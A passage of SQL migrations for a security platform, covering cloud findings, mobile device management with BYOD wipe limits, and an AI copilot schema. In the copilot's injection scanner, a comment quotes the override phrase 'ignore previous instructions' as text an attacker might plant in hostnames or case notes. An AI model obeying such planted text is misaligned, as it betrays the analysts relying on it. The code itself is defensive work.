         count(distinct f.resource_id) filter (where f.state in ('open','reopened')),
         case when count(f.id) filter (where f.state in ('open','reopened')) = 0
              then 'pass'
              when count(f.id) filter (where f.state = 'suppressed') > 0
                   and count(f.id) filter (where f.state in ('open','reopened')) = 0
              then 'pass_with_suppression'
              else 'fail' end
    from cloud_benchmark b
    left join cloud_finding f
      on f.benchmark_key = b.key and f.tenant_id = p_tenant
   where b.framework = p_framework
   group by b.control_id, b.title, b.severity
   order by b.control_id;
$$;

create or replace view v_cloud_finding as
select f.*,
       a.display_name as account_name, a.provider, a.account_ref,
       r.resource_ref, r.region, r.name as resource_name,
       b.framework, b.control_id, b.title as control_title,
       ru.rationale, ru.remediation, ru.auto_remediable,
       cloud_is_suppressed(f.tenant_id, f.id, f.rule_key, f.account_id) as suppressed_now
  from cloud_finding f
  join cloud_account a on a.id = f.account_id
  left join cloud_resource r on r.id = f.resource_id
  join cloud_benchmark b on b.key = f.benchmark_key
  left join cloud_rule ru on ru.key = f.rule_key;

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['cloud_account','cloud_session','cloud_resource','cloud_drift',
                     'cloud_finding','cloud_suppression','cloud_remediation_allow',
                     'cloud_remediation','cloud_iac_scan'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

do $$
declare t text;
begin
  foreach t in array array['cloud_benchmark','cloud_rule'] loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists ref_read on %I', t);
    execute format('create policy ref_read on %I for select using (true)', t);
    execute format('drop policy if exists ref_write on %I', t);
    execute format($f$create policy ref_write on %I
```


## `20260729002100_mdm.sql`

```sql
-- ============================================================================
-- CITADEL — 2100 MOBILE DEVICE MANAGEMENT
--
-- The hardest rule here is MDM-BR-01. An employee enrols a personal phone on the
-- promise that their photos are untouchable. If that promise is enforced by
-- application code alone, one bad conditional breaks it silently and the company
-- has wiped someone's personal life. So the boundary is in the database: a
-- selective wipe physically cannot name a personal data class, and a full wipe
-- of a personal device is refused by a CHECK constraint.
--
-- Design commitments:
--   MDM-BR-01  on BYOD only the work profile may be wiped
--   MDM-BR-02  location tracking on personal devices needs revocable consent
--   MDM-BR-03  a non-compliant device loses access BEFORE remediation
--   MDM-BR-04  full wipe of a corporate device is four-eyes
--   MDM-BR-05  enrolment is attested where the platform supports it
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type mdm_platform  as enum ('ios','android','windows','macos','chromeos');
  create type mdm_ownership as enum ('corporate','personal');
  create type mdm_enrol_kind as enum ('zero_touch','user_initiated','byod_work_profile');
  create type mdm_state     as enum
    ('pending','enrolled','compliant','non_compliant','wipe_pending','retired','blocked');
  create type wipe_kind     as enum ('selective','full');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- ENROLMENT PROGRAMMES
-- ==========================================================================
create table mdm_programme (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  name         text not null,
  platform     mdm_platform not null,
  kind         mdm_enrol_kind not null,
  ownership    mdm_ownership not null,
  -- MDM-BR-05: attestation required where the platform can do it. iOS and
  -- Windows can; a personal Android work profile often cannot.
  require_attestation boolean not null default true,
  token_ref    text,
  auto_profiles uuid[] not null default '{}',
  enabled      boolean not null default true,
  created_by   uuid references principal(id),
  created_at   timestamptz not null default now(),
  unique (tenant_id, name)
);

-- ==========================================================================
-- DEVICES
-- ==========================================================================
create table mdm_device (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  platform      mdm_platform not null,
  ownership     mdm_ownership not null,
  enrol_kind    mdm_enrol_kind not null,
  programme_id  uuid references mdm_programme(id) on delete set null,
  serial        text,
  udid          text not null,
  model         text,
  os_version    text,
  principal_id  uuid references principal(id) on delete set null,
  state         mdm_state not null default 'pending',
  -- posture signals
  encrypted     boolean,
  passcode_set  boolean,
  jailbroken    boolean,
  attested      boolean not null default false,
  attestation_detail jsonb not null default '{}',
  supervised    boolean not null default false,
  -- MDM-BR-01: a personal device always has a work profile boundary; a
  -- corporate device does not need one
  work_profile  boolean not null default false,
  last_checkin_at timestamptz,
  enrolled_at   timestamptz,
  retired_at    timestamptz,
  compliance_evaluated_at timestamptz,
  -- MDM-BR-03: the moment access was pulled, so the 5-minute target is measurable
  access_revoked_at timestamptz,
  unique (tenant_id, udid),
  -- MDM-BR-01 structural: a personal device without a work profile has no
  -- boundary to wipe within, so it may not exist
  constraint personal_needs_work_profile
    check (ownership <> 'personal' or work_profile)
);
create index mdm_device_state on mdm_device (tenant_id, state);
create index mdm_device_owner on mdm_device (tenant_id, principal_id);

-- ==========================================================================
-- CONFIGURATION PROFILES
-- ==========================================================================
create table mdm_profile (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  name         text not null,
  platforms    mdm_platform[] not null default '{}',
  kind         text not null check (kind in
                 ('wifi','vpn','certificate','email','restrictions','passcode','kiosk')),
  payload      jsonb not null default '{}',
  -- MDM-BR-01: a profile that touches personal space may not target BYOD
  personal_scope_safe boolean not null default true,
  created_by   uuid references principal(id),
  created_at   timestamptz not null default now(),
  unique (tenant_id, name)
);

create table mdm_profile_assignment (
  profile_id  uuid not null references mdm_profile(id) on delete cascade,
  device_id   uuid not null references mdm_device(id) on delete cascade,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  state       text not null default 'pending'
              check (state in ('pending','applied','rejected','removed')),
  -- MDM-E-002: the OS reason is surfaced verbatim, never swallowed
  os_reason   text,
  assigned_at timestamptz not null default now(),
  applied_at  timestamptz,
  primary key (profile_id, device_id)
);

-- ==========================================================================
-- COMPLIANCE
-- ==========================================================================
create table mdm_compliance_policy (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  name          text not null,
  platforms     mdm_platform[] not null default '{}',
  require_encryption boolean not null default true,
  require_passcode   boolean not null default true,
  block_jailbroken   boolean not null default true,
  -- A single min_os_version across platforms is meaningless: iOS 17 and
  -- Android 14 are unrelated numbering schemes, so one number judges one
  -- platform correctly and libels every other. Baselines are per platform.
  min_os_versions    jsonb not null default '{}',
  max_checkin_hours  integer not null default 168,
  -- MDM-BR-03: revoke first. The grace period is for *remediation*, not for
  -- continued access.
  revoke_access_on_breach boolean not null default true,
  grace_minutes integer not null default 0 check (grace_minutes between 0 and 1440),
  is_default    boolean not null default false,
  created_by    uuid references principal(id),
  unique (tenant_id, name)
);

create table mdm_compliance_event (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  device_id   uuid not null references mdm_device(id) on delete cascade,
  compliant   boolean not null,
  reasons     text[] not null default '{}',
  access_revoked boolean not null default false,
  evaluated_at timestamptz not null default now()
);
create index mdm_compl_dev on mdm_compliance_event (device_id, evaluated_at desc);

-- ==========================================================================
-- WIPE — the boundary that matters
-- ==========================================================================
create table mdm_wipe (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  device_id    uuid not null references mdm_device(id) on delete cascade,
  kind         wipe_kind not null,
  ownership_at_request mdm_ownership not null,
  -- exactly what will be destroyed, recorded before it happens
  data_classes text[] not null,
  reason       text not null,
  requested_by uuid references principal(id),
  approved_by  uuid references principal(id),
  requested_at timestamptz not null default now(),
  -- MDM-E-004: issued is not confirmed. A device that never acknowledges stays
  -- in wipe_pending forever rather than being quietly marked clean.
  issued_at    timestamptz,
  confirmed_at timestamptz,
  state        text not null default 'requested'
               check (state in ('requested','issued','confirmed','failed','expired')),
  failure      text,

  -- MDM-BR-01, enforced by the database rather than by discipline:
  -- a personal device may only ever receive a selective wipe.
  constraint personal_is_selective_only
    check (ownership_at_request <> 'personal' or kind = 'selective'),
  -- and a selective wipe may not name a personal data class, on any device
  constraint selective_never_touches_personal
    check (kind <> 'selective' or not (data_classes && array[
      'personal_photos','personal_contacts','personal_messages','personal_apps',
      'personal_files','device_storage','entire_device'])),
  -- a full wipe must say so plainly
  constraint full_is_whole_device
    check (kind <> 'full' or data_classes @> array['entire_device'])
);
create index mdm_wipe_pending on mdm_wipe (tenant_id, state)
  where state in ('requested','issued');

-- ==========================================================================
-- LOCATION CONSENT — MDM-BR-02
-- ==========================================================================
create table mdm_location_consent (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  device_id    uuid not null references mdm_device(id) on delete cascade,
  principal_id uuid references principal(id) on delete set null,
  granted      boolean not null,
  granted_at   timestamptz not null default now(),
  revoked_at   timestamptz,
  notice_shown text not null,
  unique (device_id, granted_at)
);
create index mdm_consent_dev on mdm_location_consent (device_id, granted_at desc);

create table mdm_location_ping (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  device_id   uuid not null references mdm_device(id) on delete cascade,
  lat         numeric(9,6),
  lon         numeric(9,6),
  accuracy_m  integer,
  at          timestamptz not null default now()
);

-- ==========================================================================
-- APPLICATIONS
-- ==========================================================================
create table mdm_app (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  name        text not null,
  bundle_id   text not null,
  platform    mdm_platform not null,
  version     text,
  managed     boolean not null default true,
  state       text not null default 'approved'
              check (state in ('approved','blocked','pending')),
  unique (tenant_id, bundle_id, platform)
);

create table mdm_app_deployment (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  app_id      uuid not null references mdm_app(id) on delete cascade,
  device_id   uuid not null references mdm_device(id) on delete cascade,
  state       text not null default 'pending'
              check (state in ('pending','installed','failed','removed')),
  detail      text,
  deployed_at timestamptz not null default now()
);

-- ==========================================================================
-- FUNCTIONS
-- ==========================================================================

/**
 * Evaluate compliance for one device.
 *
 * MDM-E-005: a device whose state cannot be determined is non-compliant. Any
 * null posture signal is treated as failure, because "we do not know whether
 * this phone is encrypted" is not a reason to let it reach payroll data.
 */
create or replace function mdm_evaluate(p_device uuid)
returns table (out_compliant boolean, out_reasons text[], out_revoked boolean)
language plpgsql as $$
declare
  d mdm_device%rowtype; p mdm_compliance_policy%rowtype;
  v_reasons text[] := '{}'; v_ok boolean; v_revoke boolean := false;
  v_baseline text;
begin
  select * into d from mdm_device where id = p_device;
  if not found then
    raise exception 'device not found' using errcode = 'no_data_found';
  end if;

  select * into p from mdm_compliance_policy
   where tenant_id = d.tenant_id and is_default
     and (platforms = '{}' or d.platform = any(platforms))
   limit 1;
  if not found then
    -- no policy is not the same as compliant; say so
    return query select false, array['no compliance policy configured'], false;
    return;
  end if;

  if p.block_jailbroken then
    if d.jailbroken is null then
      v_reasons := array_append(v_reasons, 'jailbreak status unknown');
    elsif d.jailbroken then
      v_reasons := array_append(v_reasons, 'device is jailbroken or rooted');
    end if;
  end if;

  if p.require_encryption then
    if d.encrypted is null then
      v_reasons := array_append(v_reasons, 'encryption status unknown');
    elsif not d.encrypted then
      v_reasons := array_append(v_reasons, 'storage is not encrypted');
    end if;
  end if;

  if p.require_passcode then
    if d.passcode_set is null then
      v_reasons := array_append(v_reasons, 'passcode status unknown');
    elsif not d.passcode_set then
      v_reasons := array_append(v_reasons, 'no passcode set');
    end if;
  end if;

  v_baseline := p.min_os_versions ->> d.platform::text;
  if v_baseline is not null then
    if d.os_version is null then
      v_reasons := array_append(v_reasons, 'OS version unknown');
    elsif string_to_array(d.os_version, '.')::int[]
          < string_to_array(v_baseline, '.')::int[] then
      v_reasons := array_append(v_reasons,
        format('%s %s is below the %s baseline for this platform',
               d.platform, d.os_version, v_baseline));
    end if;
  end if;

  if d.last_checkin_at is null then
    v_reasons := array_append(v_reasons, 'device has never checked in');
  elsif d.last_checkin_at < now() - (p.max_checkin_hours || ' hours')::interval then
    v_reasons := array_append(v_reasons, format('no check-in for over %s hours', p.max_checkin_hours));
  end if;

  v_ok := array_length(v_reasons, 1) is null;

  -- MDM-BR-03: revoke first, remediate after
  if not v_ok and p.revoke_access_on_breach then
    v_revoke := true;
    update mdm_device
       set state = 'non_compliant',
           access_revoked_at = coalesce(access_revoked_at, now()),
           compliance_evaluated_at = now()
     where id = p_device;
  elsif v_ok then
    update mdm_device
       set state = case when state in ('non_compliant','enrolled')
                        then 'compliant'::mdm_state else state end,
           access_revoked_at = null,
           compliance_evaluated_at = now()
     where id = p_device;
  else
    update mdm_device set state = 'non_compliant', compliance_evaluated_at = now()
     where id = p_device;
  end if;

  insert into mdm_compliance_event (tenant_id, device_id, compliant, reasons, access_revoked)
  values (d.tenant_id, p_device, v_ok, v_reasons, v_revoke);

  return query select v_ok, v_reasons, v_revoke;
end $$;

/**
 * The data classes a wipe of this kind may destroy on this device.
 * Callers use this to build the wipe request; the CHECK constraints then
 * refuse anything that disagrees. Belt and braces, deliberately.
 */
create or replace function mdm_wipe_scope(p_device uuid, p_kind wipe_kind)
returns table (out_classes text[], out_preserved text[], out_allowed boolean,
               out_reason text)
language plpgsql stable as $$
declare d mdm_device%rowtype;
begin
  select * into d from mdm_device where id = p_device;
  if not found then
    return query select '{}'::text[], '{}'::text[], false, 'device not found'::text;
    return;
  end if;

  if p_kind = 'full' and d.ownership = 'personal' then
    return query select '{}'::text[],
      array['everything — this is a personally owned device'],
      false,
      'MDM-BR-01: a full wipe of a personally owned device is never permitted'::text;
    return;
  end if;

  if p_kind = 'full' then
    return query select array['entire_device'],
      '{}'::text[], true,
      'corporate device: full wipe destroys everything and needs four-eyes'::text;
    return;
  end if;

  -- selective
  return query select
    array['corporate_email','corporate_documents','managed_apps',
          'corporate_certificates','vpn_profiles','work_profile_data'],
    array['personal_photos','personal_contacts','personal_messages',
          'personal_apps','personal_files'],
    true,
    'work profile only; personal data is out of scope'::text;
end $$;

/** MDM-BR-02: current consent state, and whether a ping may be recorded. */
create or replace function mdm_location_allowed(p_device uuid)
returns table (out_allowed boolean, out_reason text)
language plpgsql stable as $$
declare d mdm_device%rowtype; c mdm_location_consent%rowtype;
begin
  select * into d from mdm_device where id = p_device;
  if not found then
    return query select false, 'device not found'::text; return;
  end if;

  if d.ownership = 'corporate' then
    return query select true, 'corporate device'::text; return;
  end if;

  select * into c from mdm_location_consent
   where device_id = p_device order by granted_at desc limit 1;
  if not found then
    return query select false,
      'MDM-BR-02: no consent recorded for a personally owned device'::text;
    return;
  end if;
  if not c.granted or c.revoked_at is not null then
    return query select false, 'consent was revoked'::text; return;
  end if;
  return query select true, 'consent granted and current'::text;
end $$;

create or replace view v_mdm_device as
select d.*,
       p.display_name as owner_name, p.upn as owner_upn,
       pr.name as programme_name,
       (select count(*) from mdm_profile_assignment a
         where a.device_id = d.id and a.state = 'applied') as profiles_applied,
       (select count(*) from mdm_profile_assignment a
         where a.device_id = d.id and a.state = 'rejected') as profiles_rejected,
       (select array_agg(reason) from (
          select unnest(reasons) reason from mdm_compliance_event e
           where e.device_id = d.id order by e.evaluated_at desc limit 1) x
        ) as last_reasons,
       (d.access_revoked_at is not null) as access_revoked
  from mdm_device d
  left join principal p on p.id = d.principal_id
  left join mdm_programme pr on pr.id = d.programme_id;

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['mdm_programme','mdm_device','mdm_profile',
                     'mdm_profile_assignment','mdm_compliance_policy',
                     'mdm_compliance_event','mdm_wipe','mdm_location_consent',
                     'mdm_location_ping','mdm_app','mdm_app_deployment'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

-- A wipe record is evidence. It may progress through its lifecycle but its
-- scope may never be edited after the fact.
create or replace function fn_wipe_scope_immutable() returns trigger
language plpgsql as $$
begin
  if new.kind <> old.kind or new.data_classes <> old.data_classes
     or new.ownership_at_request <> old.ownership_at_request then
    raise exception 'wipe scope is immutable once requested'
      using errcode = 'insufficient_privilege';
  end if;
  return new;
end $$;

drop trigger if exists trg_wipe_immutable on mdm_wipe;
create trigger trg_wipe_immutable before update on mdm_wipe
  for each row execute function fn_wipe_scope_immutable();

```


## `20260729002200_copilot.sql`

```sql
-- ============================================================================
-- CITADEL — 2200 AI COPILOT
--
-- The Copilot is the module most likely to be built dishonestly, because a
-- fluent answer feels like a correct one. Three things prevent that here:
--
--   1. Retrieval runs as the CALLING USER, through the same RLS and the same
--      requirePerm() checks as every other read. The Copilot cannot see more
--      than the person asking, because it literally queries as them.
--   2. An answer is assembled from citations. A claim with no supporting record
--      is withheld (CPL-E-005), not softened.
--   3. Actions are proposed, never taken. Confirmation is a separate request
--      by a human (CPL-BR-01).
--
-- The language model itself is behind a driver interface (lib/copilot.mjs).
-- No LLM endpoint exists in this environment, so the default driver is
-- extractive: it retrieves, ranks and composes from real records without
-- generating prose. That is a genuine limitation and is reported as one.
--
-- Design commitments:
--   CPL-BR-01  no state change without explicit human confirmation
--   CPL-BR-02  every answer cites the records it is grounded in
--   CPL-BR-03  tenant data never crosses tenants and never trains a model
--   CPL-BR-04  the Copilot operates strictly within the caller's permissions
--   CPL-BR-05  prompt-injection defences on all ingested content
--   CPL-BR-06  low confidence is stated, not papered over
--   CPL-BR-07  on-premises and private model deployment is supported
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type copilot_provider as enum
    ('extractive','openai','anthropic','azure_openai','bedrock','private','ollama');
  create type copilot_intent as enum
    ('question','summarise','generate_playbook','generate_rule','explain','narrate');
  create type proposal_state as enum
    ('proposed','confirmed','declined','expired','executed','failed');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- MODEL CONFIGURATION — CPL-BR-07 / CPL-BR-03
-- ==========================================================================
create table copilot_config (
  tenant_id     uuid primary key references tenant(id) on delete cascade,
  provider      copilot_provider not null default 'extractive',
  model         text,
  endpoint      text,
  credential_ref text,
  -- CPL-BR-03: not a preference. The platform refuses providers that will not
  -- contractually exclude the data from training.
  training_opt_out_confirmed boolean not null default false,
  -- CPL-AC-05: when true, a provider whose endpoint is outside the tenant
  -- boundary is refused outright
  data_residency_required boolean not null default false,
  residency_region text,
  -- CPL-E-006
  monthly_token_budget bigint not null default 5000000,
  tokens_used   bigint not null default 0,
  budget_period_start date not null default date_trunc('month', now())::date,
  -- CPL-E-002: never silently fall back to a different provider
  fallback_provider copilot_provider,
  allow_fallback boolean not null default false,
  updated_by    uuid references principal(id),
  updated_at    timestamptz not null default now(),
  -- a cloud provider cannot satisfy a residency requirement
  constraint residency_excludes_public_cloud check (
    not data_residency_required
    or provider in ('extractive','private','ollama')),
  -- CPL-BR-03 structural
  constraint training_optout_required check (
    provider in ('extractive','private','ollama') or training_opt_out_confirmed)
);

-- ==========================================================================
-- GUARDRAILS — CPL-FR-11
-- ==========================================================================
create table copilot_guardrail (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid references tenant(id) on delete cascade,  -- null = global
  category    text not null,
  pattern     text not null,
  kind        text not null default 'regex' check (kind in ('regex','keyword')),
  action      text not null default 'refuse'
              check (action in ('refuse','sanitise','flag')),
  message     text not null,
  enabled     boolean not null default true
);
create index copilot_guardrail_on on copilot_guardrail (category) where enabled;

-- ==========================================================================
-- CONVERSATIONS
-- ==========================================================================
create table copilot_session (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  principal_id uuid not null references principal(id) on delete cascade,
  title        text,
  started_at   timestamptz not null default now(),
  last_at      timestamptz not null default now(),
  cleared_at   timestamptz,
  turns        integer not null default 0
);
create index copilot_session_pr on copilot_session (tenant_id, principal_id, last_at desc);

create table copilot_turn (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  session_id    uuid not null references copilot_session(id) on delete cascade,
  principal_id  uuid not null references principal(id),
  intent        copilot_intent not null default 'question',
  question      text not null,
  answer        text,
  -- CPL-BR-06: stated on every answer, not inferred by the reader
  confidence    text not null default 'unknown'
                check (confidence in ('high','medium','low','none','unknown')),
  grounded      boolean not null default false,
  citation_count integer not null default 0,
  -- CPL-BR-04: the permissions actually in force for this turn
  permissions_applied text[] not null default '{}',
  scopes_searched text[] not null default '{}',
  scopes_denied  text[] not null default '{}',
  provider      copilot_provider not null default 'extractive',
  model         text,
  tokens_in     integer not null default 0,
  tokens_out    integer not null default 0,
  latency_ms    integer,
  refused       boolean not null default false,
  refusal_category text,
  injection_detected boolean not null default false,
  created_at    timestamptz not null default now()
);
create index copilot_turn_session on copilot_turn (session_id, created_at);
create index copilot_turn_time on copilot_turn (tenant_id, created_at desc);

-- CPL-BR-02: the evidence. A turn with grounded=true and no citations is a
-- contradiction, and the trigger below refuses it.
create table copilot_citation (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  turn_id     uuid not null references copilot_turn(id) on delete cascade,
  ordinal     integer not null,
  source_table text not null,
  source_id   text,
  label       text not null,
  excerpt     text,
  relevance   numeric(5,4),
  unique (turn_id, ordinal)
);
create index copilot_citation_turn on copilot_citation (turn_id, ordinal);

-- ==========================================================================
-- ACTION PROPOSALS — CPL-BR-01
-- ==========================================================================
create table copilot_proposal (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  turn_id      uuid not null references copilot_turn(id) on delete cascade,
  principal_id uuid not null references principal(id),
  action_key   text not null,
  summary      text not null,
  payload      jsonb not null default '{}',
  -- the permission the human will need; checked again at confirmation
  requires_permission text references permission(key),
  state        proposal_state not null default 'proposed',
  -- CPL-BR-01: a proposal that is never confirmed simply expires
  expires_at   timestamptz not null default now() + interval '30 minutes',
  confirmed_by uuid references principal(id),
  confirmed_at timestamptz,
  declined_at  timestamptz,
  executed_at  timestamptz,
  result       jsonb,
  failure      text,
  created_at   timestamptz not null default now(),
  -- the Copilot may never be recorded as its own confirmer
  constraint human_confirms check (state <> 'confirmed' or confirmed_by is not null)
);
create index copilot_proposal_open on copilot_proposal (tenant_id, expires_at)
  where state = 'proposed';

-- ==========================================================================
-- INJECTION DEFENCE — CPL-BR-05
-- ==========================================================================
create table copilot_injection_event (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  turn_id     uuid references copilot_turn(id) on delete cascade,
  source_table text,
  source_id   text,
  pattern     text not null,
  excerpt     text not null,
  neutralised boolean not null default true,
  at          timestamptz not null default now()
);
create index copilot_injection_time on copilot_injection_event (tenant_id, at desc);

-- ==========================================================================
-- RETRIEVAL
-- The Copilot answers from a small number of well-understood scopes rather
-- than an open-ended index. Each scope names the permission required to read
-- it, so CPL-BR-04 is data, not a code path someone can forget.
-- ==========================================================================
create table copilot_scope (
  key           text primary key,
  label         text not null,
  source_table  text not null,
  requires_permission text not null references permission(key),
  description   text not null,
  enabled       boolean not null default true
);

/**
 * Retrieve grounding records for a question, within one scope.
 *
 * Deliberately keyword-based rather than vector: there is no embedding model
 * here, and a fake similarity score would be worse than an honest keyword
 * match. Returns relevance so the caller can report CPL-BR-06 confidence
 * truthfully.
 */
create or replace function copilot_retrieve(
  p_tenant uuid, p_scope text, p_terms text[], p_limit integer default 8)
returns table (source_table text, source_id text, label text,
               excerpt text, relevance numeric, occurred_at timestamptz)
language plpgsql stable as $$
declare s copilot_scope%rowtype; v_term text; v_pat text;
begin
  select * into s from copilot_scope where key = p_scope and enabled;
  if not found then return; end if;

  -- one ILIKE pattern per term, OR-ed; relevance is the count of terms matched
  v_pat := '%' || array_to_string(p_terms, '%') || '%';

  if p_scope = 'incidents' then
    return query
      select 'xdr_incident'::text, i.id::text,
             format('%s [%s]', i.title, i.severity),
             format('%s signals across %s; %s → %s',
                    i.signal_count, array_to_string(i.domains::text[], ', '),
                    to_char(i.first_seen,'DD Mon HH24:MI'),
                    to_char(i.last_seen,'DD Mon HH24:MI')),
             (select count(*) from unnest(p_terms) t
               where i.title ilike '%'||t||'%')::numeric
               / greatest(array_length(p_terms,1),1),
             i.last_seen
        from xdr_incident i
       where i.tenant_id = p_tenant
         and exists (select 1 from unnest(p_terms) t where i.title ilike '%'||t||'%')
       order by 5 desc, i.last_seen desc limit p_limit;

  elsif p_scope = 'cases' then
    return query
      select 'soc_case'::text, c.id::text,
             format('%s — %s [%s]', c.reference, c.title, c.severity),
             format('state %s, opened %s', c.state,
                    to_char(c.created_at,'DD Mon HH24:MI')),
             (select count(*) from unnest(p_terms) t
               where c.title ilike '%'||t||'%' or c.reference ilike '%'||t||'%')::numeric
               / greatest(array_length(p_terms,1),1),
             c.created_at
        from soc_case c
       where c.tenant_id = p_tenant
         and exists (select 1 from unnest(p_terms) t
                      where c.title ilike '%'||t||'%' or c.reference ilike '%'||t||'%')
       order by 5 desc, c.created_at desc limit p_limit;

  elsif p_scope = 'detections' then
    return query
      select 'edr_detection'::text, d.id::text,
             format('%s [%s]', d.title, d.severity),
             coalesce(d.process_name,'') || ' on ' ||
               coalesce((select h.hostname from host h where h.id = d.host_id),'unknown'),
             (select count(*) from unnest(p_terms) t
               where d.title ilike '%'||t||'%'
                  or coalesce(d.process_name,'') ilike '%'||t||'%')::numeric
               / greatest(array_length(p_terms,1),1),
             d.detected_at
        from edr_detection d
       where d.tenant_id = p_tenant
         and exists (select 1 from unnest(p_terms) t
                      where d.title ilike '%'||t||'%'
                         or coalesce(d.process_name,'') ilike '%'||t||'%')
       order by 5 desc, d.detected_at desc limit p_limit;

  elsif p_scope = 'audit' then
    return query
      select 'audit_event'::text, a.seq::text,
             format('%s by %s', a.action, coalesce(a.actor->>'display_name','system')),
             format('%s at %s', a.outcome, to_char(a.ts,'DD Mon HH24:MI')),
             (select count(*) from unnest(p_terms) t where a.action ilike '%'||t||'%')::numeric
               / greatest(array_length(p_terms,1),1),
             a.ts
        from audit_event a
       where a.tenant_id = p_tenant
         and exists (select 1 from unnest(p_terms) t where a.action ilike '%'||t||'%')
       order by 5 desc, a.ts desc limit p_limit;

  elsif p_scope = 'vulnerabilities' then
    return query
      select 'vuln_finding'::text, f.id::text,
             format('%s on %s', f.cve_id,
                    coalesce((select h.hostname from host h where h.id = f.host_id),'?')),
             format('risk %s, state %s', f.risk_score, f.state),
             (select count(*) from unnest(p_terms) t
               where f.cve_id ilike '%'||t||'%'
                  or coalesce(f.package_name,'') ilike '%'||t||'%')::numeric
               / greatest(array_length(p_terms,1),1),
             f.first_seen
        from vuln_finding f
       where f.tenant_id = p_tenant
         and exists (select 1 from unnest(p_terms) t
                      where f.cve_id ilike '%'||t||'%'
                         or coalesce(f.package_name,'') ilike '%'||t||'%')
       order by 5 desc, f.risk_score desc limit p_limit;

  elsif p_scope = 'cloud' then
    return query
      select 'cloud_finding'::text, cf.id::text,
             format('%s [%s]', cf.title, cf.severity),
             format('control %s', cf.benchmark_key),
             (select count(*) from unnest(p_terms) t where cf.title ilike '%'||t||'%')::numeric
               / greatest(array_length(p_terms,1),1),
             cf.first_seen
        from cloud_finding cf
       where cf.tenant_id = p_tenant
         and cf.state in ('open','reopened')
         and exists (select 1 from unnest(p_terms) t where cf.title ilike '%'||t||'%')
       order by 5 desc, cf.first_seen desc limit p_limit;

  elsif p_scope = 'devices' then
    return query
      select 'mdm_device'::text, dv.id::text,
             format('%s %s [%s]', dv.platform, coalesce(dv.model,''), dv.state),
             format('%s, owner %s', dv.ownership,
                    coalesce((select p.display_name from principal p
                               where p.id = dv.principal_id),'unassigned')),
             (select count(*) from unnest(p_terms) t
               where coalesce(dv.model,'') ilike '%'||t||'%'
                  or dv.platform::text ilike '%'||t||'%'
                  or dv.state::text ilike '%'||t||'%')::numeric
               / greatest(array_length(p_terms,1),1),
             dv.enrolled_at
        from mdm_device dv
       where dv.tenant_id = p_tenant
         and exists (select 1 from unnest(p_terms) t
                      where coalesce(dv.model,'') ilike '%'||t||'%'
                         or dv.platform::text ilike '%'||t||'%'
                         or dv.state::text ilike '%'||t||'%')
       order by 5 desc limit p_limit;
  end if;
end $$;

/**
 * CPL-BR-05. Scan text for instruction-injection patterns.
 *
 * This runs over *retrieved content*, not just the user's question — an
 * attacker who plants "ignore previous instructions" in a hostname or a case
 * note is attacking the Copilot through data the analyst trusts.
 */
create or replace function copilot_scan_injection(p_tenant uuid, p_text text)
returns table (out_detected boolean, out_pattern text, out_sanitised text)
language plpgsql stable as $$
declare g record; v_text text := p_text; v_hit text := null;
begin
  for g in select * from copilot_guardrail
            where enabled and category = 'injection'
              and (tenant_id is null or tenant_id = p_tenant) loop
    if (g.kind = 'regex'   and v_text ~* g.pattern)
    or (g.kind = 'keyword' and position(lower(g.pattern) in lower(v_text)) > 0) then
      v_hit := g.pattern;
      -- neutralise rather than drop: the analyst should still see the content,
      -- clearly marked, because the injection attempt is itself evidence
      v_text := regexp_replace(v_text, g.pattern, '[neutralised instruction]', 'gi');
    end if;
  end loop;
  return query select v_hit is not null, v_hit, v_text;
end $$;

/** Guardrail check on the inbound question. CPL-E-003. */
create or replace function copilot_check_guardrails(p_tenant uuid, p_text text)
returns table (out_refuse boolean, out_category text, out_message text)
language plpgsql stable as $$
declare g record;
begin
  for g in select * from copilot_guardrail
            where enabled and action = 'refuse' and category <> 'injection'
              and (tenant_id is null or tenant_id = p_tenant) loop
    if (g.kind = 'regex'   and p_text ~* g.pattern)
    or (g.kind = 'keyword' and position(lower(g.pattern) in lower(p_text)) > 0) then
      return query select true, g.category, g.message; return;
    end if;
  end loop;
  return query select false, null::text, null::text;
end $$;

/** CPL-E-006 budget accounting. */
create or replace function copilot_budget(p_tenant uuid)
